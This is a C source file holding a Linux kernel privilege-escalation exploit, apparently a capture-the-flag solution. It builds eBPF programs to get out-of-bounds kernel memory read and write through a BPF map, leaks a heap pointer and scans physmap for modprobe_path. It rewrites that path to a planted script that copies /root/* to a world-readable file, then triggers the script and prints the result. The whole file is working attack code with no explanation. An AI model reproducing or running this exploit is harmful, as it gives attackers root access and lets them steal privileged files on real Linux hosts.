#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int try_modprobe_at(int64_t off) {
    uint64_t v = arb_read(off);
    /* Check for "/sbin" = 0x6e6962732f (little endian) */
    if ((v & 0xFFFFFFFFFFULL) == 0x6e6962732fULL) {
        printf("Found /sbin @%ld (0x%lx) = %lx\n", off, (uint64_t)off, v);
        char *c = (char*)&v;
        if (c[5]=='/' && c[6]=='m') {  /* /sbin/m... */
            printf(">>> modprobe HIT! Overwriting...\n");
            arb_write(off, 0x782f706d742fULL);  /* "/tmp/x" */
            uint64_t check = arb_read(off);
            printf("Verify: %lx\n", check);
            system("/tmp/p 2>/dev/null");
            sleep(1);
            puts("=== FLAG ===");
            system("cat /tmp/f 2>/dev/null");
            system("cat /root/* 2>/dev/null");
            return 1;
        }
    }
    return 0;
}

int main() {
    setbuf(stdout, NULL);
    puts("=== PWN v16 ===");

    mfd = map_c();
    if (mfd < 0) { puts("map fail"); return 1; }

    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    /* Get physmap pointer from map structure */
    uint64_t heap = 0;
    for (int64_t off = -0x800; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v && (v >> 48) == 0xffff && (v >> 32) != 0xffffffff) {
            heap = v;
            break;
        }
    }
    if (!heap) { puts("no heap"); return 1; }
    printf("heap_va=%lx\n", heap);

    /* Calculate physmap base (round heap VA down to GB boundary) */
    uint64_t physmap_base = heap & 0xFFFFFFC000000000ULL;  /* Mask to ~1GB alignment */
    uint64_t heap_phys = heap - physmap_base;
    printf("physmap_base~=%lx heap_phys~=%lx (%ldMB)\n",
           physmap_base, heap_phys, heap_phys >> 20);

    /* modprobe_path file offset: 0x12be1e0
     * Within-page offset: 0x1e0
     * Kernel typically at physical 0x1000000 (16MB)
     * So modprobe at physical ~0x22be1e0 (~35MB)
     */

    /* Calculate expected offset from heap to modprobe in physmap */
    /* Both are in physmap, so offset = mp_phys - heap_phys */
    int64_t mp_phys = 0x1000000 + 0x12be1e0;  /* ~0x22be1e0 */
    int64_t expected_off = mp_phys - (int64_t)heap_phys;
    printf("mp_phys=0x%lx expected_off=%ld (0x%lx)\n",
           (uint64_t)mp_phys, expected_off, (uint64_t)expected_off);

    /* Phase 1: Search around expected offset ±2MB at 4KB steps */
    puts("Phase 1: ±2MB around expected offset...");
    for (int64_t delta = 0; delta < 0x200000; delta += 0x1000) {
        /* Try both directions */
        if (try_modprobe_at(expected_off + delta + 0x1e0)) return 0;
        if (delta > 0 && try_modprobe_at(expected_off - delta + 0x1e0)) return 0;

        if (delta % 0x80000 == 0 && delta > 0)
            printf("±%ldKB\n", delta >> 10);
    }

    /* Phase 2: Search forward (kernel might be at higher physical) */
    puts("Phase 2: Forward 0 to +64MB at 8KB...");
    for (int64_t off = 0; off < 0x4000000; off += 0x2000) {
        if (try_modprobe_at(off + 0x1e0)) return 0;
        if (try_modprobe_at(off + 0x11e0)) return 0;  /* Try next page offset */
        if (off % 0x800000 == 0 && off > 0) printf("+%ldMB\n", off >> 20);
    }

    /* Phase 3: Search backward (kernel at lower physical) */
    puts("Phase 3: Backward 0 to -64MB at 8KB...");
    for (int64_t off = 0; off > -0x4000000; off -= 0x2000) {
        if (try_modprobe_at(off + 0x1e0)) return 0;
        if (try_modprobe_at(off + 0x11e0)) return 0;
        if ((-off) % 0x800000 == 0 && off < 0) printf("-%ldMB\n", (-off) >> 20);
    }

    puts("Not found");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
